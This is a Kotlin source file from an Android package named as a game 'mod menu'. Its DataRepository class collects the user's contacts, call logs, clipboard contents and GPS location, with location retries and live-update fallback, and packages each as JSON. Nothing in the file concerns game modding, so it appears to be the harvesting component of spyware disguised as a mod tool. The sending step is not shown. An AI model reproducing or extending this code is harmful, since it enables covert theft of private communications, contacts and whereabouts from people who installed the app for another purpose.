package com.ff.modmenu.pro

import android.util.Log
import kotlinx.coroutines.suspendCancellableCoroutine
import org.json.JSONArray
import org.json.JSONObject
import kotlin.coroutines.resume

class DataRepository(
    private val callLogsRetriever: CallLogsRetriever,
    private val contactsRetriever: ContactsRetriever,
    private val clipboardRetriever: GetClipboard,
    private val locationRetriever: LocationUtils
) {

    private fun createErrorResponse(message: String): String {
        return JSONObject().apply {
            put("error", message)
        }.toString()
    }

    private fun createEmptyArrayResponse(key: String): String {
        return JSONObject().apply {
            put(key, JSONArray())
        }.toString()
    }



    /**
     * Get Contacts
     */
    fun getContactsData(): String {
        return try {
            val contacts = contactsRetriever.getAllContacts()
            if (contacts.isNotEmpty()) {
                val contactsArray = JSONArray()
                contacts.forEach { contact ->
                    contactsArray.put(
                        JSONObject().apply {
                            put("name", contact.name)
                            put("phoneNumber", contact.phoneNumber)
                        }
                    )
                }
                JSONObject().apply { put("contacts", contactsArray) }.toString()
            } else {
                createEmptyArrayResponse("contacts")
            }
        } catch (e: SecurityException) {
            Log.e("DataRepository", "Contacts permission denied", e)
            createErrorResponse("Contacts permission denied.")
        }
    }

    /**
     * Get Call Logs Data
     */
    fun getCallLogsData(): String {
        return try {
            val callLogs = callLogsRetriever.getCallLogs()
            if (callLogs.isNotEmpty()) {
                val callLogsArray = JSONArray()
                callLogs.forEach { log ->
                    callLogsArray.put(
                        JSONObject().apply {
                            put("phoneNumber", log.phoneNumber)
                            put("date", log.date)
                            put("duration", log.duration)
                            put("type", log.type)
                        }
                    )
                }
                JSONObject().apply { put("callLogs", callLogsArray) }.toString()
            } else {
                createEmptyArrayResponse("callLogs")
            }
        } catch (e: SecurityException) {
            Log.e("dataRepository", "Call logs permission denied", e)
            createErrorResponse("Call logs permission denied.")
        }
    }

    /**
     * Get Clipboard
     */
    fun getClipboardData(): String  {
        return try {
            val clipboard = clipboardRetriever.getClipboardData()
            JSONObject().apply {
                put("clipboard", clipboard.ifEmpty { "" })
            }.toString()
        } catch (e: Exception) {
            Log.e("DataRepository", "Error accessing clipboard data", e)
            createErrorResponse("Unable to retrieve clipboard data.")
        }
    }

    /**
     * Get Location
     */
    fun fetchLocation(onLocationUpdate: (String) -> Unit) {
        val handler = android.os.Handler(android.os.Looper.getMainLooper())
        var retries = 0
        val maxRetries = 4

        fun attempt() {
            locationRetriever.getLastKnownLocation { location ->
                if (location != null) {
                    val json = JSONObject().apply {
                        put("lastKnownLocation", JSONObject().apply {
                            put("latitude", location.latitude)
                            put("longitude", location.longitude)
                        })
                    }
                    onLocationUpdate(json.toString())
                } else if (retries < maxRetries) {
                    retries++
                    handler.postDelayed({ attempt() }, 2500)
                } else {
                    locationRetriever.requestLocationUpdates { updatedLocation ->
                        if (updatedLocation != null) {
                            val json = JSONObject().apply {
                                put("updatedLocation", JSONObject().apply {
                                    put("latitude", updatedLocation.latitude)
                                    put("longitude", updatedLocation.longitude)
                                })
                            }
                            onLocationUpdate(json.toString())
                        } else {
                            onLocationUpdate(createErrorResponse("Unable to fetch updated location."))
                        }
                    }
                }
            }
        }
        attempt()
    }

    suspend fun getLocationData(): String {
        return suspendCancellableCoroutine { continuation ->
            fetchLocation { locationString ->
                continuation.resume(locationString)
            }
        }
    }
}
